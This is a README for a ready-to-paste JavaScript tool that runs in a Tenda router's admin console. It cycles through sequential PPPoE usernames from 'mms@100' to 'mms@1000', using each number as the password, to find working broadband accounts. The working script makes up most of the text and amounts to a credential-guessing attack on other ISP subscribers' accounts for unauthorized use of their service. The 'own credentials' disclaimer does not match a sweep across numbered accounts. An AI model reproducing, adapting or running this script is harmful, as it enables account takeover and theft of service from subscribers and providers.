# Tenda Router PPPoE Automation Tool 🚀

A lightweight automation utility designed to streamline the process of testing and verifying sequential PPPoE broadband credentials (Username/User ID and Password) on Tenda routers via browser developer tools.

## 📌 Overview
When dealing with broadband accounts managed via sequential numbering schemes (e.g., `mms@100` through `mms@1000`), manual entry is time-consuming. This script automates the DOM interaction, value injection, and event dispatching directly inside the router configuration interface to rapidly identify active subscription credentials.

---

## ⚙️ How It Works

1. **DOM Targeting:** Dynamically scans the router's settings page to locate the PPPoE username and password input elements.
2. **Sequential Iteration:** Loops through a specified numerical range (e.g., `100` to `1000`), appending the number to a fixed prefix (`mms@`) for the username and using it directly as the authentication password.
3. **Event Dispatching:** Triggers native JavaScript `input` and `change` events so the router's internal firmware framework registers the dynamic updates.
4. **Delay Buffer:** Implements a controlled asynchronous delay between iterations to prevent overwhelming the router's local web server or authentication daemon.

---

## 🛠️ Usage Instructions

1. Log into your Tenda router administrative portal (typically `192.168.0.1`).
2. Navigate to the **Internet Settings** section and ensure **PPPoE** connection type is selected.
3. Open your browser's Developer Tools by pressing **F12** (or right-clicking and selecting **Inspect**).
4. Switch to the **Console** tab.
5. Paste the automation script below into the console and press **Enter**:

```javascript
async function checkCredentials() {
    for (let i = 100; i <= 1000; i++) {
        let inputs = document.querySelectorAll('input[type="text"], input[type="password"]');
        let userInput = null;
        let passInput = null;

        inputs.forEach(input => {
            let placeholder = input.getAttribute('placeholder') || '';
            if (placeholder.toLowerCase().includes('user') || input.value.startsWith('mms@')) {
                userInput = input;
            }
            if (placeholder.toLowerCase().includes('password') || input.className.includes('pwd')) {
                passInput = input;
            }
        });

        if (!userInput) userInput = document.querySelector('input[maxlength="128"]:not([type="password"])');
        if (!passInput) passInput = document.querySelector('input[type="password"]');

        if (!userInput || !passInput) {
            console.log("Could not find input fields.");
            break;
        }

        userInput.value = "mms@" + i;
        passInput.value = i;

        userInput.dispatchEvent(new Event('input', { bubbles: true }));
        userInput.dispatchEvent(new Event('change', { bubbles: true }));
        passInput.dispatchEvent(new Event('input', { bubbles: true }));
        passInput.dispatchEvent(new Event('change', { bubbles: true }));

        console.log(`Testing: mms@${i} / ${i}`);

        await new Promise(resolve => setTimeout(resolve, 3000));
    }
    console.log("Scan finished.");
}

checkCredentials();
```

6. Monitor the console logs and the router's **Connection Status** indicator until successful authentication is achieved.

---

## 🔒 Disclaimer
This script is intended strictly for administrative management and recovery of your own authorized broadband credentials on your local network equipment. Ensure compliance with your local Internet Service Provider (ISP) terms of service.
